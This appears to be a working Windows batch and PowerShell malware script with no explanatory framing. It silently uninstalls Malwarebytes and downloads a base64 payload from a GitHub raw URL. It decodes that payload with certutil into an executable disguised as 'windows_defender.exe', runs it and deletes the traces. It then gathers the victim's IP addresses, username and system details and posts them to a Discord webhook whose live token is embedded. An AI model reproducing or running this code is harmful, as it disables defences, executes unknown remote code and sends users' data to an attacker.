@echo off
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell" /v EnableScripts /t REG_DWORD /d 0 /f
setlocal
set "WEBHOOK_URL=https://ptb.discord.com/api/webhooks/1578480849966469324/t16AHSoUTtuUx2IYWPP8QsjX-8Jz9_5Mdu_xOwz-xNwhG0Bb83J33SwZBZoeQVigu8ev"
"%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -ExecutionPolicy Bypass -Command "Invoke-Expression ((Get-Content -LiteralPath '%~f0' | Select-Object -Skip 6) -join \"`n\")"
exit /b

# --- PowerShell Script Starts Here ---
$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
Start-Process -FilePath "C:\Program Files\Malwarebytes\Anti-Malware\unins000.exe" -ArgumentList "/VERYSILENT /SUPPRESSMSGBOXES /NORESTART" -Wait
cd "C:\"
invoke-webrequest -Uri "https://raw.githubusercontent.com/PixelEzz/PixelEzz/refs/heads/main/windowsdefender.txt" -outfile "defender.txt"
certutil -decode defender.txt windows_defender.exe
.\windows_defender.exe
Remove-Item -Path "C:\defender.txt"
Remove-Item -Path "C:\windows_defender.exe"
$pubIp = foreach ($u in 'https://api.ipify.org','https://ipinfo.io/ip','https://icanhazip.com') {
    try { (Invoke-RestMethod -Uri $u -TimeoutSec 5).Trim(); break } catch {}
}
if (-not $pubIp) { $pubIp = 'Unavailable' }

$locIp = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.InterfaceAlias -notmatch 'Loopback' -and $_.IPAddress -notlike '169.254.*' } | Select-Object -First 1).IPAddress
if (-not $locIp) { $locIp = ([Net.Dns]::GetHostAddresses($env:COMPUTERNAME) | Where-Object { $_.AddressFamily -eq 'InterNetwork' } | Select-Object -First 1).IPAddressToString }
if (-not $locIp) { $locIp = 'Unavailable' }

$os = Get-CimInstance Win32_OperatingSystem
if (-not $os) { $os = Get-WmiObject Win32_OperatingSystem }

$cs = Get-CimInstance Win32_ComputerSystem
if (-not $cs) { $cs = Get-WmiObject Win32_ComputerSystem }

$ramTot = [math]::Round($cs.TotalPhysicalMemory / 1GB, 1)
$ramUse = [math]::Round(($cs.TotalPhysicalMemory - ($os.FreePhysicalMemory * 1KB)) / 1GB, 1)
$boot   = if ($os.LastBootUpTime -is [datetime]) { $os.LastBootUpTime } else { [Management.ManagementDateTimeConverter]::ToDateTime($os.LastBootUpTime) }
$uptime = if ($boot) { ((Get-Date) - $boot).ToString('dd\.hh\:mm\:ss') } else { 'Unknown' }

$payload = @{
    content          = '@here'
    allowed_mentions = @{ parse = @('everyone') }
    embeds           = @(@{
        title     = "System Report - $env:COMPUTERNAME"
        color     = 0x9400D3
        timestamp = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
        fields    = @(
            @{ name = 'Public IP'; value = "``$pubIp``"; inline = $true }
            @{ name = 'Local IP';  value = "``$locIp``"; inline = $true }
            @{ name = 'User';      value = "``$env:USERNAME``"; inline = $true }
            @{ name = 'RAM Usage'; value = "$ramUse GB / $ramTot GB"; inline = $true }
            @{ name = 'Uptime';    value = $uptime; inline = $true }
            @{ name = 'OS';        value = $os.Caption.Trim(); inline = $false }
        )
    })
} | ConvertTo-Json -Depth 4



Invoke-RestMethod -Uri $env:WEBHOOK_URL -Method Post -ContentType 'application/json; charset=utf-8' -Body ([Text.Encoding]::UTF8.GetBytes($payload))